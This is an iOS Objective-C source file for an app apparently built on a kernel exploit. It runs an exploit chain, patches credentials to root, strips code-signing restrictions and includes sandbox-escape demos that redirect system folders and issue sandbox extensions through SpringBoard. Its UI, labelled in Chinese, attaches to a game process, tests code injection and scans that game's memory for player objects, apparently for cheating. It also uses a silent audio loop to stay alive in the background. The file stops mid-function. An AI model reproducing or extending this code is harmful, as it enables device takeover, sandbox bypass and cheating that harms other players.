//
//  ViewController.m
//  darksword-kexploit-fun
//
//  Created by seo on 3/24/26.
//

#import "ViewController.h"
#import "LogTextView.h"
#import "kexploit/kexploit_opa334.h"
#import "kexploit/krw.h"
#import "kexploit/kutils.h"
#import "kexploit/vnode.h"
#import "kexploit/offsets.h"
#import "kpf/patchfinder.h"
#import "utils/hexdump.h"
#import "utils/process.h"
#import "utils/file.h"
#import "utils/sandbox.h"
#import "TaskRop/RemoteCall.h"
#import <mach/mach.h>
extern kern_return_t mach_vm_deallocate(vm_map_t target_task, mach_vm_address_t address, mach_vm_size_t size);
extern int g_vm_quiet;
#import "TaskRop/VM.h"
#import "TaskRop/PAC.h"

#import "WeirdTrick/ucred.h"
#import "WeirdTrick/csflags.h"

#import <sys/mount.h>
#import <sys/stat.h>
#import <copyfile.h>
#import <dlfcn.h>
#import <strings.h>
#import <AVFoundation/AVFoundation.h>

static uint64_t remote_alloc_str(const char *str)
{
    uint64_t len = strlen(str) + 1;
    uint64_t buf = do_remote_call_stable(5, "malloc", len, 0,0,0,0,0,0,0);
    if (buf) remote_writeStr(buf, str);
    return buf;
}

static uint64_t remote_sel(const char *name)
{
    uint64_t str = remote_alloc_str(name);
    uint64_t sel = do_remote_call_stable(5, "sel_registerName", str, 0,0,0,0,0,0,0);
    do_remote_call_stable(5, "free", str, 0,0,0,0,0,0,0);
    return sel;
}

static uint64_t remote_getClass(const char *name)
{
    uint64_t str = remote_alloc_str(name);
    uint64_t cls = do_remote_call_stable(5, "objc_getClass", str, 0,0,0,0,0,0,0);
    do_remote_call_stable(5, "free", str, 0,0,0,0,0,0,0);
    return cls;
}

static uint64_t remote_msg(uint64_t obj, uint64_t sel,
    uint64_t a0, uint64_t a1, uint64_t a2, uint64_t a3)
{
    return do_remote_call_stable(5, "objc_msgSend",
        obj, sel, a0, a1, a2, a3, 0, 0);
}

void five_icon_dock(void)
{
    init_remote_call("SpringBoard", false);
    printf("[5ICON] Starting...\n");

    uint64_t selShared    = remote_sel("sharedInstance");
    uint64_t selIconMgr   = remote_sel("iconManager");
    uint64_t selDockView  = remote_sel("dockListView");
    uint64_t selModel     = remote_sel("model");
    uint64_t selModel2    = remote_sel("iconListModel");
    uint64_t selGridGet   = remote_sel("gridSize");
    uint64_t selGridSet   = remote_sel("setGridSize:");
    uint64_t selLayout    = remote_sel("layout");
    uint64_t selLayoutCfg = remote_sel("layoutConfiguration");
    uint64_t selSetCols   = remote_sel("setNumberOfPortraitColumns:");
    uint64_t selPerform   = remote_sel("performSelectorOnMainThread:withObject:waitUntilDone:");
    uint64_t selSetNeedsLayout = remote_sel("setNeedsLayout");

    printf("[5ICON] Selectors registered\n");
    usleep(100000);  // 100ms — 런타임 락 안정화 대기

    // Step 1: SBIconController 클래스 → sharedInstance
    uint64_t cls = remote_getClass("SBIconController");
    if (!cls) { printf("[5ICON] SBIconController not found\n"); return; }
    usleep(50000);

    uint64_t ctrl = remote_msg(cls, selShared, 0,0,0,0);
    if (!ctrl) { printf("[5ICON] sharedInstance failed\n"); return; }
    printf("[5ICON] ctrl = 0x%llx\n", ctrl);
    usleep(50000);

    // Step 2: iconManager → dockListView
    uint64_t mgr = remote_msg(ctrl, selIconMgr, 0,0,0,0);
    usleep(50000);

    uint64_t dock = 0;
    if (mgr) dock = remote_msg(mgr, selDockView, 0,0,0,0);
    if (!dock) dock = remote_msg(ctrl, selDockView, 0,0,0,0);
    if (!dock) { printf("[5ICON] dockListView not found\n"); return; }
    printf("[5ICON] dock = 0x%llx\n", dock);
    usleep(50000);

    // Step 3: model → setGridSize: (columns = 5)
    uint64_t model = remote_msg(dock, selModel, 0,0,0,0);
    if (!model) model = remote_msg(dock, selModel2, 0,0,0,0);
    if (model) {
        uint64_t oldGrid = remote_msg(model, selGridGet, 0,0,0,0) & 0xFFFFFFFF;
        uint64_t newGrid = (oldGrid & 0xFFFF0000) | 5;
        usleep(50000);
        remote_msg(model, selGridSet, newGrid, 0,0,0);
        printf("[5ICON] gridSize 0x%llx -> 0x%llx\n", oldGrid, newGrid);
    }
    usleep(50000);

    // Step 4: layout → layoutConfiguration → setNumberOfPortraitColumns: 5
    uint64_t layout = remote_msg(dock, selLayout, 0,0,0,0);
    if (layout) {
        usleep(50000);
        uint64_t cfg = remote_msg(layout, selLayoutCfg, 0,0,0,0);
        if (cfg) {
            usleep(50000);
            remote_msg(cfg, selSetCols, 5, 0,0,0);
            printf("[5ICON] portraitColumns -> 5\n");
        }
    }
    usleep(50000);

    // [dock performSelectorOnMainThread:@selector(setNeedsLayout) withObject:nil waitUntilDone:NO]
    remote_msg(dock, selPerform, selSetNeedsLayout, 0 /*nil*/, 0 /*NO*/, 0);

    printf("[5ICON] done\n");
    destroy_remote_call();
}

int escape_sbx_demo(void) {
    NSString *mountPath = [NSString stringWithFormat:@"%@%@", NSHomeDirectory(), @"/Documents/sbx_escaped"];
    [[NSFileManager defaultManager] removeItemAtPath:mountPath error:nil];
    [[NSFileManager defaultManager] createDirectoryAtPath:mountPath withIntermediateDirectories:NO attributes:nil error:nil];
    
    uint64_t orig_to_v_data = vnode_redirect_folder(mountPath.UTF8String, "/private/var/mobile/Media");
        
    NSArray *folderContents = [[NSFileManager defaultManager] contentsOfDirectoryAtPath:mountPath error:nil];
    for (NSString *fileName in folderContents) {
        NSLog(@"fileName: %@", fileName);
    }
    vnode_unredirect_folder(mountPath.UTF8String, orig_to_v_data);
    
    return 0;
}

extern uint64_t g_kernel_slide;
extern uint64_t g_RC_trojanMem;
extern int64_t sandbox_extension_consume(const char *extension_token);
int escape_sbx_demo2(void) {
    // to reduce taken time?
//    const char* target = "lsd";
//    const char* target = "calaccessd";
    const char* target = "SpringBoard";
    
    
    init_remote_call(target, false);
    
    uint64_t memRemote = g_RC_trojanMem;
    uint64_t pathRemote = memRemote;
    remote_writeStr(pathRemote, "/");
    
    const char* appSandboxReadExt = "com.apple.app-sandbox.read-write";
    uint64_t sandboxExtensionEntry = memRemote + 0x100;
    remote_writeStr(sandboxExtensionEntry, appSandboxReadExt);
    
    uint64_t tokenRemote = do_remote_call_stable(1000, "sandbox_extension_issue_file", sandboxExtensionEntry, pathRemote, 0, 0, 0, 0, 0, 0);
    printf("[%s:%d] tokenRemote = 0x%llx\n", __FUNCTION__, __LINE__, tokenRemote);
    
    
    char token[0x4000];
    memset(token, 0, 0x4000);
    remote_read(tokenRemote, token, 0x4000);
    printf("[%s:%d] Got token = %s\n", __FUNCTION__, __LINE__, token);
    
    int64_t success = sandbox_extension_consume(token);
    if(success != 1) {
        printf("[%s:%d] sandbox_extension_consume failed, ret = 0x%llx\n", __FUNCTION__, __LINE__, success);
        return -1;
    }
    printf("[%s:%d] sandbox_extension_consume success\n", __FUNCTION__, __LINE__);
    
    destroy_remote_call();
    
    return 0;
}

int escape_sbx_demo3(void) {
    if(patch_sandbox_ext() == 0) {
        printf("successfully patched sbx extension\n");
    } else {
        printf("failed to patch sbx extension...\n");
    }
    return 0;
}



@interface ViewController ()
@property (strong, nonatomic) IBOutlet UITextView *logView;
@property (nonatomic, strong) UISwitch *guardSwitch;
@property (nonatomic, strong) AVAudioPlayer *guardPlayer;
@property (nonatomic, strong) UILabel *statusLabel;
@property (nonatomic, strong) UIButton *rootBtn;
@property (nonatomic, strong) UIButton *dummyUnused;
@property (nonatomic, assign) BOOL didBuild;
@end

@implementation ViewController

static volatile int g_rootDone = 0;

- (void)viewDidLoad {
    [super viewDidLoad];
    log_init();
    printf("[i] 内核读写面板已就绪\n");
    printf("[i] 先点「获取 ROOT」\n");
}

- (void)viewDidLayoutSubviews {
    [super viewDidLayoutSubviews];
    if (self.didBuild) return;
    self.didBuild = YES;
    [self buildUI];
}

#pragma mark - 界面

- (UILabel *)addSection:(NSString *)text y:(CGFloat)y width:(CGFloat)w {
    UILabel *l = [[UILabel alloc] initWithFrame:CGRectMake(20, y, w - 40, 20)];
    l.text = text;
    l.textColor = [UIColor colorWithWhite:0.55 alpha:1];
    l.font = [UIFont systemFontOfSize:13];
    [self.view addSubview:l];
    return l;
}

- (UIButton *)addButton:(NSString *)title action:(SEL)sel y:(CGFloat)y width:(CGFloat)w {
    UIButton *b = [UIButton buttonWithType:UIButtonTypeSystem];
    b.frame = CGRectMake(16, y, w - 32, 48);
    [b setTitle:title forState:UIControlStateNormal];
    [b setTitleColor:[UIColor colorWithRed:0.30 green:0.58 blue:1.0 alpha:1.0] forState:UIControlStateNormal];
    [b setTitleColor:[UIColor colorWithWhite:0.4 alpha:1] forState:UIControlStateDisabled];
    b.titleLabel.font = [UIFont systemFontOfSize:17 weight:UIFontWeightMedium];
    b.backgroundColor = [UIColor colorWithWhite:0.14 alpha:1];
    b.layer.cornerRadius = 10;
    [b addTarget:self action:sel forControlEvents:UIControlEventTouchUpInside];
    [self.view addSubview:b];
    return b;
}

- (void)buildUI {
    self.view.backgroundColor = [UIColor colorWithWhite:0.05 alpha:1];
    CGFloat w = self.view.bounds.size.width;
    CGFloat y = self.view.safeAreaInsets.top + 12;

    UILabel *title = [[UILabel alloc] initWithFrame:CGRectMake(16, y, w - 32, 30)];
    title.text = @"内核读写";
    title.textColor = [UIColor whiteColor];
    title.font = [UIFont boldSystemFontOfSize:24];
    [self.view addSubview:title];
    y += 38;

    self.statusLabel = [[UILabel alloc] initWithFrame:CGRectMake(16, y, w - 32, 18)];
    self.statusLabel.text = @"状态：未获取 ROOT";
    self.statusLabel.textColor = [UIColor colorWithWhite:0.6 alpha:1];
    self.statusLabel.font = [UIFont systemFontOfSize:13];
    [self.view addSubview:self.statusLabel];
    y += 26;

    [self addSection:@"进程守护" y:y width:w];
    y += 24;
    UIView *guardRow = [[UIView alloc] initWithFrame:CGRectMake(16, y, w - 32, 48)];
    guardRow.backgroundColor = [UIColor colorWithWhite:0.14 alpha:1];
    guardRow.layer.cornerRadius = 10;
    UILabel *gl = [[UILabel alloc] initWithFrame:CGRectMake(14, 0, 180, 48)];
    gl.text = @"后台保活";
    gl.textColor = [UIColor whiteColor];
    gl.font = [UIFont systemFontOfSize:17];
    [guardRow addSubview:gl];
    self.guardSwitch = [[UISwitch alloc] initWithFrame:CGRectMake(w - 32 - 65, 8, 51, 31)];
    self.guardSwitch.on = YES;
    [self.guardSwitch addTarget:self action:@selector(onGuardChanged) forControlEvents:UIControlEventValueChanged];
    [guardRow addSubview:self.guardSwitch];
    [self.view addSubview:guardRow];
    y += 58;

    [self addSection:@"权限管理" y:y width:w];
    y += 24;
    self.rootBtn = [self addButton:@"获取 ROOT" action:@selector(onGetRoot) y:y width:w];
    y += 56;
    [self addButton:@"清理 ROOT" action:@selector(onCleanRoot) y:y width:w];
    y += 64;

    [self addSection:@"辅助功能" y:y width:w];
    y += 24;
    [self addButton:@"获取游戏进程" action:@selector(onAttachGame) y:y width:w];
    y += 56;
    [self addButton:@"读游戏头（自动基址）" action:@selector(onReadGameHeader) y:y width:w];
    y += 56;
    [self addButton:@"扫描玩家对象" action:@selector(onScanPlayers) y:y width:w];
    y += 56;

    if (self.logView) [self.logView removeFromSuperview];
    CGFloat bottom = self.view.safeAreaInsets.bottom;
    LogTextView *tv = [[LogTextView alloc] initWithFrame:CGRectMake(0, y, w, self.view.bounds.size.height - y - bottom)];
    tv.layer.borderWidth = 1;
    tv.layer.borderColor = [UIColor colorWithWhite:0.18 alpha:1].CGColor;
    [self.view addSubview:tv];

    // 进程守护默认开着：App 一进来就上保活，避免切后台被系统回收
    dispatch_after(dispatch_time(DISPATCH_TIME_NOW, (int64_t)(0.3 * NSEC_PER_SEC)),
                   dispatch_get_main_queue(), ^{ [self startGuard]; });
}

#pragma mark - 动作

- (void)onGetRoot {
    if (g_rootDone) { printf("[i] ROOT 已经获取过了\n"); return; }
    self.rootBtn.enabled = NO;
    self.statusLabel.text = @"状态：执行漏洞链，别锁屏…";
    self.statusLabel.textColor = [UIColor systemOrangeColor];
    printf("[*] 开始执行漏洞链，约 10-60 秒\n");

    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
        kexploit_opa334();
        printf("[*] 内核读写就绪\n");
        printf("[i] 提权前 uid=%d gid=%d\n", getuid(), getgid());
        int ret = patch_ucred_structure();
        printf("[i] 提权返回 %d，现在 uid=%d gid=%d\n", ret, getuid(), getgid());

        uint32_t cs = get_csflags() | CS_DEBUGGED | CS_PLATFORM_BINARY | CS_GET_TASK_ALLOW;
        cs &= ~(CS_RESTRICT | CS_HARD | CS_KILL);
        patch_csflags(cs);
        printf("[i] csflags -> 0x%X\n", get_csflags());

        print_os_details();
        g_rootDone = 1;

        dispatch_async(dispatch_get_main_queue(), ^{
            BOOL ok = (getuid() == 0);
            self.statusLabel.text = ok ? @"状态：ROOT 已获取，内核读写可用" : @"状态：ROOT 失败";
            self.statusLabel.textColor = ok ? [UIColor systemGreenColor] : [UIColor systemRedColor];
            self.rootBtn.enabled = YES;
        });
    });
}

- (void)onCleanRoot {
    if (!g_rootDone) { printf("[i] 还没有 ROOT\n"); return; }
    cleanup_kexploit_opa334();
    g_rootDone = 0;
    printf("[*] 已清理 ROOT 环境\n");
    self.statusLabel.text = @"状态：未获取 ROOT";
    self.statusLabel.textColor = [UIColor colorWithWhite:0.6 alpha:1];
}

static uint64_t g_gameProc = 0, g_gameTask = 0, g_gameMap = 0, g_gameBase = 0;
static BOOL build_game_task_port(void);
static BOOL rd_game(uint64_t addr, void *buf, size_t len);
static BOOL rd_mem(uint64_t addr, void *out, size_t n);
static int g_gamePid = 0;

- (void)onAttachGame {
    if (!g_rootDone) { printf("[!] 先点「获取 ROOT」\n"); return; }

    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
        uint64_t proc = proc_find_by_name("CounterFlame");
        if (proc == 0 || proc == (uint64_t)-1) {
            printf("[错误] 未找到目标进程（请启动游戏后重试）\n");
            return;
        }
        int pid = (int)kread32(proc + off_proc_p_pid);
        uint64_t task = proc_task(proc);
        uint64_t map = task_get_vm_map(task);
        g_gameProc = proc;
        g_gameTask = task;
        g_gameMap = map;
        g_gamePid = pid;
        printf("[成功] 已绑定 CounterFlame\n");
        printf("[i] pid=%d proc=%#llx task=%#llx vm_map=%#llx\n", pid, proc, task, map);

        dispatch_after(dispatch_time(DISPATCH_TIME_NOW, (int64_t)(0.2 * NSEC_PER_SEC)),
                       dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
            build_game_task_port();
        });
    });
}

- (void)onInject {
    if (!g_rootDone) { printf("[!] 先点「获取 ROOT」\n"); return; }
    if (!g_gameProc) { printf("[!] 先点「获取游戏进程」\n"); return; }

    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
        uint32_t cands[] = { 0x330, 0x388, 0x390 };
        int n = (int)(sizeof(cands) / sizeof(cands[0]));

        for (int i = 0; i < n; i++) {
            off_thread_guard_exc_info_code = cands[i];
            printf("[试 %d/%d] guard_exc_info_code = 0x%x\n", i + 1, n, cands[i]);

            int rc = init_remote_call("CounterFlame", false);
            if (rc == 0) {
                uint64_t rpid = do_remote_call_stable(200, "getpid", 0, 0, 0, 0, 0, 0, 0, 0);
                printf("[成功] 0x%x 是对的，远程 getpid=%llu（目标 %d）\n",
                       cands[i], rpid, g_gamePid);
                if ((int)rpid == g_gamePid) {
                    printf("[成功] 远程通道成立，可以在游戏里执行代码\n");
                } else {
                    printf("[i] 通道通了但返回值对不上，可能有沙箱/端口差异\n");
                }
                destroy_remote_call();
                return;
            }
            printf("[失败] 0x%x 不行\n", cands[i]);
        }
        printf("[错误] 三个值都不行，注入这条路要换方案\n");
    });
}

- (void)onReadGameHeader {
    if (!g_rootDone || !g_gameProc) { printf("[!] 先获取 ROOT 和游戏进程\n"); return; }

    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
        __block uint64_t base = 0;
        vm_map_iterate_entries(g_gameMap, ^(uint64_t start, uint64_t end, uint64_t entry, BOOL *stop) {
            if (end - start >= 0x8000) { base = start; *stop = YES; }
        });
        if (!base) { printf("[错误] 没找到主二进制的映射\n"); return; }

        g_gameBase = base;
        printf("[i] 游戏基址 = %#llx\n", base);

        struct VMShmem sh = vm_map_remote_page(g_gameMap, base);
        if (!sh.used) { printf("[错误] 映射失败\n"); return; }

        uint32_t magic = *(uint32_t *)sh.localAddress;
        printf("[+] %#llx -> %#x\n", base, magic);
        if (magic == 0xfeedfacf) {
            printf("[成功] 读到 Mach-O 头，跨进程读通了\n");
        } else {
            printf("[!] 值不是 Mach-O 头，位置可能不对\n");
        }
    });
}


- (void)onScanPlayers { ui_scan_players(); }

#pragma mark - 守护

- (void)onGuardChanged {
    if (self.guardSwitch.isOn) [self startGuard];
    else [self stopGuard];
}

- (NSString *)guardAudioPath {
    NSString *path = [NSTemporaryDirectory() stringByAppendingPathComponent:@"guard16.wav"];
    if ([[NSFileManager defaultManager] fileExistsAtPath:path]) return path;

    uint32_t sampleRate = 44100;
    uint32_t dataLen = sampleRate * 2;              // 1 秒, 16bit 单声道
    uint32_t chunkSize = 36 + dataLen;
    uint32_t byteRate = sampleRate * 2;
    uint32_t fmtLen = 16, sub2 = dataLen;
    uint16_t fmt = 1, ch = 1, align = 2, bits = 16;

    NSMutableData *d = [NSMutableData data];
    [d appendBytes:"RIFF" length:4];
    [d appendBytes:&chunkSize length:4];
    [d appendBytes:"WAVEfmt " length:8];
    [d appendBytes:&fmtLen length:4];
    [d appendBytes:&fmt length:2];
    [d appendBytes:&ch length:2];
    [d appendBytes:&sampleRate length:4];
    [d appendBytes:&byteRate length:4];
    [d appendBytes:&align length:2];
    [d appendBytes:&bits length:2];
    [d appendBytes:"data" length:4];
    [d appendBytes:&sub2 length:4];
    NSMutableData *zeros = [NSMutableData dataWithLength:dataLen];
    [d appendData:zeros];
    [d writeToFile:path atomically:YES];
    return path;
}

- (void)startGuard {
    NSError *err = nil;
    AVAudioSession *s = [AVAudioSession sharedInstance];
    BOOL ok = [s setCategory:AVAudioSessionCategoryPlayback
                     withOptions:AVAudioSessionCategoryOptionMixWithOthers error:&err];
    printf("[守护] setCategory %s %s\n", ok ? "ok" : "fail",
           err ? err.localizedDescription.UTF8String : "");
    err = nil;
    ok = [s setActive:YES error:&err];
    printf("[守护] setActive %s %s\n", ok ? "ok" : "fail",
           err ? err.localizedDescription.UTF8String : "");

    err = nil;
    NSURL *url = [NSURL fileURLWithPath:[self guardAudioPath]];
    self.guardPlayer = [[AVAudioPlayer alloc] initWithContentsOfURL:url error:&err];
    if (!self.guardPlayer) {
        printf("[守护] 创建播放器失败: %s\n", err ? err.localizedDescription.UTF8String : "?");
        return;
    }
    self.guardPlayer.numberOfLoops = -1;
    self.guardPlayer.volume = 0.06;
    BOOL played = [self.guardPlayer play];
    printf("[守护] play=%d 时长=%.1f秒，已循环\n", played, self.guardPlayer.duration);

    [[NSNotificationCenter defaultCenter] addObserver:self
        selector:@selector(onAudioInterrupt:)
        name:AVAudioSessionInterruptionNotification object:nil];

    [self keepAlive];
}

// 被别的 App（游戏）抢走音频会话时，自己抢回来
- (void)onAudioInterrupt:(NSNotification *)n {
    if (!self.guardSwitch.isOn) return;
    NSNumber *t = n.userInfo[AVAudioSessionInterruptionTypeKey];
    if (!t || t.unsignedIntegerValue != AVAudioSessionInterruptionTypeBegan) return;
    dispatch_after(dispatch_time(DISPATCH_TIME_NOW, (int64_t)(0.6 * NSEC_PER_SEC)),
                   dispatch_get_main_queue(), ^{
        if (!self.guardSwitch.isOn) return;
        NSError *e = nil;
        AVAudioSession *s = [AVAudioSession sharedInstance];
        [s setCategory:AVAudioSessionCategoryPlayback
           withOptions:AVAudioSessionCategoryOptionMixWithOthers error:&e];
        e = nil;
        [s setActive:YES error:&e];
        [self.guardPlayer play];
        printf("[守护] 音频被打断，已抢回 %s\n", e ? e.localizedDescription.UTF8String : "ok");
    });
}

// 后台任务续期，和音频双重保险：快到期就重新申请一个新任务
- (void)keepAlive {
    if (!self.guardSwitch.isOn) return;
    __block UIBackgroundTaskIdentifier tid = UIBackgroundTaskInvalid;
    tid = [[UIApplication sharedApplication] beginBackgroundTaskWithExpirationHandler:^{
        if (tid != UIBackgroundTaskInvalid) {
            [[UIApplication sharedApplication] endBackgroundTask:tid];
            tid = UIBackgroundTaskInvalid;
        }
        dispatch_after(dispatch_time(DISPATCH_TIME_NOW, (int64_t)(1 * NSEC_PER_SEC)),
                       dispatch_get_main_queue(), ^{ [self keepAlive]; });
    }];
    dispatch_after(dispatch_time(DISPATCH_TIME_NOW, (int64_t)(20 * NSEC_PER_SEC)),
                   dispatch_get_main_queue(), ^{
        if (tid != UIBackgroundTaskInvalid) {
            [[UIApplication sharedApplication] endBackgroundTask:tid];
            tid = UIBackgroundTaskInvalid;
        }
        [self keepAlive];
    });
}

- (void)stopGuard {
    [self.guardPlayer stop];
    self.guardPlayer = nil;
    [[AVAudioSession sharedInstance] setActive:NO error:nil];
    printf("[守护] 已关闭\n");
}

@end

void ui_list_mappings(void) {
    if (!g_rootDone || !g_gameProc) { printf("[!] 先获取 ROOT 和游戏进程\n"); return; }
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
        printf("[*] CounterFlame 内存映射（前 40 块）:\n");
        __block int n = 0;
        vm_map_iterate_entries(g_gameMap, ^(uint64_t start, uint64_t end, uint64_t entry, BOOL *stop) {
            printf("  %#llx - %#llx   size %#llx\n", start, end, end - start);
            if (++n >= 40) *stop = YES;
        });
        printf("[i] 共列出 %d 块\n", n);
    });
}

void ui_list_processes(void) {
    if (!g_rootDone) { printf("[!] 先点「获取 ROOT」\n"); return; }
    dispatch_async(dispatch_get_global_queue(0, 0), ^{
        uint64_t me = proc_self();
        if (!me) { printf("[!] proc_self 失败\n"); return; }

        uint64_t head = me;
        for (int i = 0; i < 4096; i++) {
            uint64_t prev = kread_ptr(head + off_proc_p_list_le_prev);
            if (!prev || prev == me) break;
            head = prev;
        }

        printf("%5s  %s\n", "PID", "进程名");
        int n = 0;
        uint64_t p = head;
        while (p && n < 2048) {
            int pid = (int)kread32(p + off_proc_p_pid);
            char *nm = proc_get_p_name(p);
            printf("%5d  %s\n", pid, nm ? nm : "?");
            p = kread_ptr(p + off_proc_p_list_le_next);
            n++;
        }
        printf("[i] 共 %d 个进程\n", n);
    });
}

#pragma mark - Settings 页

@interface SettingsVC : UIViewController
@property (nonatomic, strong) UILabel *sec;
@property (nonatomic, strong) UIButton *b1;
@property (nonatomic, strong) UIButton *b2;
@property (nonatomic, strong) UILabel *tip;
@end

@implementation SettingsVC

- (UIButton *)mkBtn:(NSString *)title sel:(SEL)sel {
    UIButton *b = [UIButton buttonWithType:UIButtonTypeSystem];
    [b setTitle:title forState:UIControlStateNormal];
    [b setTitleColor:[UIColor colorWithRed:0.30 green:0.58 blue:1.0 alpha:1.0] forState:UIControlStateNormal];
    b.titleLabel.font = [UIFont systemFontOfSize:17 weight:UIFontWeightMedium];
    b.backgroundColor = [UIColor colorWithWhite:0.14 alpha:1];
    b.layer.cornerRadius = 10;
    [b addTarget:self action:sel forControlEvents:UIControlEventTouchUpInside];
    [self.view addSubview:b];
    return b;
}

- (void)viewDidLoad {
    [super viewDidLoad];
    self.view.backgroundColor = [UIColor colorWithWhite:0.05 alpha:1];

    self.sec = [[UILabel alloc] init];
    self.sec.text = @"调试工具";
    self.sec.textColor = [UIColor colorWithWhite:0.55 alpha:1];
    self.sec.font = [UIFont systemFontOfSize:13];
    [self.view addSubview:self.sec];

    self.b1 = [self mkBtn:@"列出内存映射" sel:@selector(onMaps)];
    self.b2 = [self mkBtn:@"列出所有进程" sel:@selector(onProcs)];

    self.tip = [[UILabel alloc] init];
    self.tip.numberOfLines = 2;
    self.tip.text = @"需要先获取 ROOT；结果显示在 Log 页";
    self.tip.textColor = [UIColor colorWithWhite:0.4 alpha:1];
    self.tip.font = [UIFont systemFontOfSize:12];
    [self.view addSubview:self.tip];
}

- (void)viewDidLayoutSubviews {
    [super viewDidLayoutSubviews];
    CGFloat w = self.view.bounds.size.width;
    CGFloat top = self.view.safeAreaInsets.top;   // 导航栏之后的安全区
    if (top < 1) top = 8;

    CGFloat y = top + 4;
    self.sec.frame = CGRectMake(16, y, w - 32, 18); y += 26;
    self.b1.frame  = CGRectMake(16, y, w - 32, 48); y += 56;
    self.b2.frame  = CGRectMake(16, y, w - 32, 48); y += 56;
    self.tip.frame = CGRectMake(16, y, w - 32, 34);
}

- (void)onMaps  { ui_list_mappings(); }
- (void)onProcs { ui_list_processes(); }

@end

#pragma mark - 玩家对象扫描（外部，不注入）

// ===== 伪造游戏 task port：拿到后可直接 mach_vm_read，不碰 vm_map =====
extern kern_return_t mach_vm_read_overwrite(vm_map_t target_task, mach_vm_address_t address,
                                            mach_vm_size_t size, mach_vm_address_t data,
                                            mach_vm_size_t *outsize);

static mach_port_t g_gameTaskPort = MACH_PORT_NULL;

static BOOL build_game_task_port(void) {
    // 停用：改 ipc_port/ipc_entry 会造成内核引用计数失衡 → 内核崩溃。
    // 保留空实现，直读通道不启用。
    return NO;
}

static BOOL rd_game(uint64_t addr, void *buf, size_t len) {
    if (g_gameTaskPort == MACH_PORT_NULL) return NO;
    mach_vm_size_t out = 0;
    return mach_vm_read_overwrite(g_gameTaskPort, addr, len,
                                  (mach_vm_address_t)buf, &out) == KERN_SUCCESS && out == len;
}

static double mem_mb(void) {
    struct task_basic_info info; mach_msg_type_number_t n = TASK_BASIC_INFO_COUNT;
    if (task_info(mach_task_self(), TASK_BASIC_INFO, (task_info_t)&info, &n) != KERN_SUCCESS) return -1;
    return info.resident_size / 1048576.0;
}

static BOOL xptr(uint64_t v) { return v >= 0x100000000ULL && v < 0x8000000000ULL && !(v & 7); }

static void shm_free(struct VMShmem *sh) {
    if (!sh->used) return;
    vm_deallocate(mach_task_self(), sh->localAddress, sh->size ? sh->size : 0x4000);
    if (sh->port) mach_port_deallocate(mach_task_self(), (mach_port_t)sh->port);
    sh->used = false;
}

// 跨页读一小段（单页映射，调用量小）
static BOOL rd_mem(uint64_t addr, void *out, size_t n) {
    uint64_t page = addr & ~0x3FFFull;
    uint64_t off  = addr & 0x3FFFull;
    if (off + n > 0x4000) return NO;
    struct VMShmem sh = vm_map_remote_page(g_gameMap, page);
    if (!sh.used) return NO;
    memcpy(out, (uint8_t *)sh.localAddress + off, n);
    shm_free(&sh);
    return YES;
}
// 读 il2cpp 类名：klass -> +0x10 name 指针 -> C 字符串
static const char *klass_name(uint64_t klass, char *out, int n) {
    out[0] = 0;
    if (!xptr(klass)) { snprintf(out, n, "(klass 无效)"); return out; }
    uint64_t namep = 0;
    if (!rd_mem(klass + 0x10, &namep, 8)) { snprintf(out, n, "(读不到 name 指针)"); return out; }
    if (!xptr(namep)) { snprintf(out, n, "(namep=%#llx 不是堆指针)", namep); return out; }
    char b[48] = {0};
    if (!rd_mem(namep, b, n < 40 ? n : 40)) { snprintf(out, n, "(namep=%#llx 读不到串)", namep); return out; }
    b[n - 1] = 0;
    int i = 0;
    while (i < n - 1 && b[i] >= 0x20 && b[i] < 0x7f) { out[i] = b[i]; i++; }
    out[i] = 0;
    if (!i) snprintf(out, n, "(空串 namep=%#llx)", namep);
    return out;
}
// il2cpp 对象头是 klass 指针，Il2CppClass.name @0x10 —— 直接拿类名验证
static uint64_t g_kseen[24];
static int8_t   g_kres[24];
static int      g_kn = 0;

static BOOL is_player_class(uint64_t klass) {
    if (!xptr(klass)) return NO;
    for (int i = 0; i < g_kn; i++) if (g_kseen[i] == klass) return g_kres[i] == 1;

    int8_t res = 0;
    uint64_t namep = 0;
    if (rd_mem(klass + 0x10, &namep, 8) && xptr(namep)) {
        char b[32] = {0};
        if (rd_mem(namep, b, 24) && strncmp(b, "PlayerController", 16) == 0) res = 1;
    }
    if (g_kn < 24) { g_kseen[g_kn] = klass; g_kres[g_kn] = res; g_kn++; }
    return res == 1;
}

void ui_scan_players(void) {
    if (!g_rootDone || !g_gameMap) { printf("[!] 先获取 ROOT 和游戏进程\n"); return; }
    static int busy = 0;
    if (busy) { printf("[i] 上一轮还在扫\n"); return; }
    busy = 1;

    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
        printf("[*] 扫描中（每块均匀采样）…\n");
        g_vm_quiet = 1;

        const int MAXCHUNK = 2000;
        const int MAXCAND = 1024;
        __block int pages = 0, rough = 0;
        uint64_t *cand = calloc(MAXCAND, sizeof(uint64_t));
        uint64_t *candEnt = calloc(MAXCAND, sizeof(uint64_t));  // 候选所属内存块
        __block int cn = 0;
        uint8_t *buf = malloc(0x400000);                       // 4MB 复用缓冲

        // ===== 阶段1：每块均匀采样，保证覆盖所有内存块 =====
        vm_map_iterate_entries(g_gameMap, ^(uint64_t start, uint64_t end, uint64_t entry, BOOL *stop) {
            uint64_t size = end - start;
            if (start <= g_gameBase && g_gameBase < end) return;
            if (size < 0x100000) return;
            int chunkCnt = 0;
            uint64_t npages = size / 0x4000;
            const uint64_t PER_CHUNK = 48;                 // 每块采 48 页
            uint64_t step = npages > PER_CHUNK ? npages / PER_CHUNK : 1;
            for (uint64_t i = 0; i < npages; i += step) {
                if (pages >= MAXCHUNK) { *stop = YES; return; }
                uint64_t a = start + i * 0x4000;
                if (a + 0x4000 > end) break;
                struct VMShmem sh = vm_map_remote_page(g_gameMap, a);
                if (!sh.used) continue;
                pages++;
                if ((pages % 50) == 0) printf("[i] 已扫 %d 页 …\n", pages);
                uint8_t *p = (uint8_t *)sh.localAddress;
                uint64_t span = 0x4000;
                for (uint64_t off = 0; off + 0xb0 < span; off += 8) {
                    uint64_t p0  = *(uint64_t *)(p + off);
                    uint64_t p30 = *(uint64_t *)(p + off + 0x30);
